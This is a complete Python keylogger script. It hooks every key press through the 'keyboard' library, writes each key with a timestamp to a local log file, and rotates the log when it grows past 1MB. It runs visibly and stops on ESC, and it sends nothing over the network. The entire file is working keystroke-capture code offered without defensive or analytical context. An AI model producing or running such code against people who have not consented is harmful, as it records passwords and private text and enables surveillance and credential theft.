import keyboard
import datetime
from pathlib import Path

def main():
    # Configuration
    LOG_FILE = "keystrokes.log"
    MAX_FILE_SIZE = 1024 * 1024  # 1MB max file size
    
    print(f"Keylogger started. Logging to {LOG_FILE} (Press ESC to stop)")
    
    # Create log file if it doesn't exist
    Path(LOG_FILE).touch(exist_ok=True)
    
    def on_key_press(event):
        try:
            # Get current timestamp
            timestamp = datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')
            
            # Handle special keys
            key = event.name
            if len(key) > 1:
                key = f"[{key.upper()}]"
            
            # Write to log file
            with open(LOG_FILE, 'a') as f:
                f.write(f"{timestamp} - {key}\n")
                
            # Rotate log file if it gets too large
            if Path(LOG_FILE).stat().st_size > MAX_FILE_SIZE:
                rotate_log(LOG_FILE)
                
        except Exception as e:
            print(f"Error logging key: {e}")
    
    def rotate_log(log_file):
        """Rotate the log file when it gets too large"""
        try:
            timestamp = datetime.datetime.now().strftime('%Y%m%d_%H%M%S')
            backup_file = f"{log_file}.{timestamp}.bak"
            Path(log_file).rename(backup_file)
            print(f"Rotated log file to {backup_file}")
        except Exception as e:
            print(f"Error rotating log file: {e}")
    
    # Set up keyboard hook
    keyboard.on_press(on_key_press)
    
    # Wait for ESC key to stop
    keyboard.wait('esc')
    
    # Clean up
    keyboard.unhook_all()
    print("Keylogger stopped.")

if __name__ == "__main__":
    main()